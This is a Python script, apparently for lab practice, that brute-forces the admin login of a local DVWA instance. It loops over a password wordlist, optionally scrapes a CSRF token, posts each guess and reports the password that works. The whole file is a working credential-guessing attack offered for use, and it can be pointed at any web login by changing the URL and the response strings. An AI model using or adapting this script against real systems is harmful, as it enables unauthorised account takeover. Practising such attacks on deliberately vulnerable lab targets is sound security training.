import requests
from bs4 import BeautifulSoup

# Variables
login_url = "http://localhost/DVWA/vulnerabilities/brute/?username=admin&password=new_password&Login=Login#"
username = "admin"
password_file = "passwords.txt"
password_field = "password"
csrf_field = ""
submit_field = "Login"
failure_message = "Username and/or password incorrect."
success_message = "Welcome to the password protected area admin"

# Start a session to maintain cookies
session = requests.Session()

# Read passwords from file
with open(password_file, "r") as file:
    passwords = file.read().splitlines()

for password in passwords:
    # Fetch the login page to extract the CSRF token (if applicable)
    response = session.get(login_url)
    soup = BeautifulSoup(response.text, "html.parser")

    # Extract the CSRF token if provided
    csrf_token = ""
    if csrf_field:
        csrf_token_input = soup.find("input", {"name": csrf_field})
        if csrf_token_input:
            csrf_token = csrf_token_input["value"]

    # Prepare login data
    login_data = {
        "username": username,
        password_field: password,
        submit_field: "Login"
    }
    if csrf_token:
        login_data[csrf_field] = csrf_token

    # Send the login request
    result = session.post(login_url, data=login_data)

    # Check the response status and content for failure or success
    if failure_message not in result.text:
        # Check for success message or a redirect (e.g., status code 3xx)
        if success_message in result.text or result.status_code == 302:  # 302 for redirect
            print(f"Success! Username: {username}, Password: {password}")
            break
        else:
            print(f"Unexpected success page. Failed attempt with password: {password}")
    else:
        print(f"Failed attempt with password: {password}")
